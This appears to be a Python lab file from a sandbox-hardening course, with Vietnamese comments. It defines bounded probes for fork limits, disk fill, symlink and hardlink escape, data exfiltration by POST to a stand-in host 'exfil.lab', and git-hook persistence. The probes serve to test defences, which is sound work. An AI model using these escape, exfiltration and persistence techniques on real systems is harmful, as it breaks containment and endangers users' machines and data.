"""Năm probe tấn công chính sandbox của bạn (phần 4). Chạy BÊN TRONG sandbox.

Mỗi probe trả về "blocked" (control đã chặn) hoặc "LEAKED" (lọt). Mọi kết quả khác coi như lọt.
Probe được thiết kế có giới hạn: không làm treo máy nếu lỡ chạy ngoài sandbox.
"""
import errno
import os
import subprocess
import urllib.request

# File mồi do lab/setup.sh tạo sẵn, nằm NGOÀI workspace. Không bao giờ trỏ vào file hệ thống thật.
OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL_URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")

# Bằng chứng cho bài 3.4: lỗi THẬT mà mỗi probe gặp (errno + thông điệp). run_probes.py in ra stderr,
# stdout vẫn chỉ là {"probe": "blocked"|"LEAKED"} cho asr.py. Không đổi cách phân loại của 5 probe gốc.
DETAILS: dict[str, str] = {}


def _why(e: BaseException) -> str:
    code = getattr(e, "errno", None)
    name = errno.errorcode.get(code, "?") if isinstance(code, int) else "-"
    reason = getattr(e, "reason", None)                  # URLError bọc lỗi gốc trong .reason
    return f"{type(e).__name__} errno={code}({name}): {e}" + (f" | reason={reason!r}" if reason else "")


def fork_probe(n: int = 500) -> str:
    """Kỳ vọng: giới hạn PIDs (vd. --pids-limit=128) chặn trước khi tạo đủ n process."""
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(["sleep", "5"]))
        DETAILS["fork_bomb"] = f"tạo đủ {n} process"
        return "LEAKED"                                  # tạo đủ n process → không có giới hạn
    except OSError as e:                                 # EAGAIN: Resource temporarily unavailable
        DETAILS["fork_bomb"] = f"dừng ở process thứ {len(procs) + 1}: {_why(e)}"
        return "blocked"
    finally:
        for p in procs:
            p.kill()
            p.wait()


def _writable_path(candidates: list[str]) -> str | None:
    """Thư mục đầu tiên thật sự ghi được. Không ghi được một chỗ thì kẻ tấn công ghi chỗ khác."""
    for d in candidates:
        probe = os.path.join(d, ".d24_write_test")
        try:
            with open(probe, "wb") as f:
                f.write(b"x")
            os.remove(probe)
            return os.path.join(d, "d24_fill.bin")
        except OSError:
            continue
    return None


def disk_probe(mb: int = 256, path: str | None = None) -> str:
    """Kỳ vọng: tmpfs có size (vd. 64m) hoặc quota báo hết chỗ trước khi ghi đủ mb.

    Probe này đo GIỚI HẠN DUNG LƯỢNG, không đo quyền ghi: nó ghi vào chỗ đầu tiên ghi được
    (D24_FILL_PATH, /tmp, rồi workspace) và chỉ tính "blocked" khi gặp lỗi hết chỗ/quota.
    Trước đây EPERM ở /tmp cũng tính là blocked — với srt trên macOS, /tmp không ghi được nên
    probe báo blocked giả, trong khi workspace ghi thoải mái.

    Lưu ý: sandbox-runtime (srt) KHÔNG giới hạn tài nguyên — chỉ chạy srt thì probe này và fork_probe
    sẽ lọt. Đó là residual risk thật; giới hạn tài nguyên đến từ container/cgroup (sandbox/runner.py).
    """
    path = path or os.environ.get("D24_FILL_PATH") or _writable_path(["/tmp", WORKSPACE])
    if path is None:
        return "error: không tìm được chỗ nào ghi được để thử giới hạn dung lượng"
    existed = os.path.exists(path)                       # chỉ dọn file do chính probe tạo ra
    written = 0
    try:
        written = 0
        with open(path, "wb") as f:
            for _ in range(mb):
                f.write(os.urandom(1 << 20))
                f.flush()
                written += 1
        DETAILS["disk_fill"] = f"ghi đủ {written} MB vào {path}"
        return "LEAKED"
    except OSError as e:
        DETAILS["disk_fill"] = f"{path} sau ~{written} MB: {_why(e)}"
        if e.errno in (errno.ENOSPC, errno.EDQUOT, errno.EFBIG):   # hết chỗ, hết quota, vượt ulimit -f
            return "blocked"
        return f"error: {e}"
    finally:
        if not existed and os.path.isfile(path):
            os.remove(path)


def _write_through(make_link, link: str, key: str) -> str:
    step = "tạo link"
    try:
        make_link(OUTSIDE, link)
        step = "ghi xuyên link"
        with open(link, "a") as f:
            f.write("x")                                 # ghi xuyên link → chạm file ngoài workspace
        DETAILS[key] = f"ghi được vào {OUTSIDE} qua {link}"
        return "LEAKED"
    except OSError as e:
        DETAILS[key] = f"{step}: {_why(e)}"
        return "blocked"
    finally:
        if os.path.lexists(link):
            os.remove(link)


def symlink_probe() -> str:
    """Kỳ vọng: đích thật của symlink nằm ngoài vùng ghi → bị từ chối."""
    return _write_through(os.symlink, os.path.join(WORKSPACE, "evil_symlink"), "symlink_traversal")


def hardlink_probe() -> str:
    """sandbox-runtime tự nêu hard link là giới hạn đã biết: nếu lọt, ghi vào residual risk."""
    return _write_through(os.link, os.path.join(WORKSPACE, "evil_hardlink"), "hard_link")


def exfil_probe(canary: str) -> str:
    """Kỳ vọng: egress proxy từ chối (exfil.lab không có trong allowlist). srt đặt sẵn HTTP(S)_PROXY."""
    try:
        with urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3) as r:
            DETAILS["exfiltration"] = f"HTTP {r.status} từ {EXFIL_URL}"
        return "LEAKED"
    except OSError as e:
        DETAILS["exfiltration"] = _why(e)
        return "blocked"


# ---------------------------------------------------------------------------------------------
# Probe thứ 6 (assignment bài 3.2): cài cắm persistence vào .git/hooks
# ---------------------------------------------------------------------------------------------
def _find_git_dir(start: str) -> str | None:
    """Thư mục .git gần nhất đi ngược lên từ workspace (agent thường chạy trong một repo)."""
    d = os.path.abspath(start)
    while True:
        if os.path.isdir(os.path.join(d, ".git")):
            return os.path.join(d, ".git")
        parent = os.path.dirname(d)
        if parent == d:
            return None
        d = parent


# Chỉ những lỗi do lớp phòng thủ tạo ra mới được tính "blocked":
#   EROFS  — bubblewrap / container bind mount read-only;  EPERM — Seatbelt (macOS), seccomp;
#   EACCES — quyền file/LSM chặn.  ENOENT (không có .git/hooks), ENOSPC... KHÔNG phải lớp phòng thủ.
HOOK_BLOCK_ERRNOS = (errno.EROFS, errno.EPERM, errno.EACCES)


def git_hook_probe(git_dir: str | None = None) -> str:
    """Kỳ vọng: .git/hooks nằm ngoài vùng ghi (hoặc bị denyWrite) → EROFS/EPERM/EACCES.

    Đòn thật: script trong sandbox ghi .git/hooks/post-checkout; lần sau NGƯỜI DÙNG chạy `git checkout`
    ở NGOÀI sandbox, hook chạy với toàn quyền của họ → thoát sandbox lâu dài (persistence).

    Có giới hạn / an toàn khi lỡ chạy ngoài sandbox:
      * tạo bằng O_CREAT|O_EXCL: KHÔNG BAO GIỜ ghi đè hook có sẵn (có sẵn → trả "error", không đụng vào);
      * mode 0o644, không chmod +x → git bỏ qua hook này, dù sót lại cũng không chạy;
      * nội dung chỉ là comment, ghi < 100 byte; luôn xóa trong finally nếu chính probe đã tạo.
    """
    git_dir = git_dir or os.environ.get("D24_GIT_DIR") or _find_git_dir(WORKSPACE)
    if git_dir is None:
        DETAILS["git_hook_persistence"] = f"không tìm thấy .git từ {WORKSPACE} trở lên"
        return "error: không tìm thấy thư mục .git"
    hooks = os.path.join(git_dir, "hooks")
    hook = os.path.join(hooks, "post-checkout")
    if os.path.lexists(hook):
        DETAILS["git_hook_persistence"] = f"{hook} đã tồn tại — không ghi đè"
        return "error: hook đã tồn tại, không ghi đè"
    created = False
    try:
        fd = os.open(hook, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o644)
        created = True
        with os.fdopen(fd, "w") as f:
            f.write("#!/bin/sh\n# d24 probe: persistence marker (vo hai, khong +x)\n")
        DETAILS["git_hook_persistence"] = f"tạo được {hook}"
        return "LEAKED"
    except OSError as e:
        DETAILS["git_hook_persistence"] = f"{hook}: {_why(e)}"
        if e.errno in HOOK_BLOCK_ERRNOS:
            return "blocked"
        return f"error: {e}"
    finally:
        if created:
            os.remove(hook)
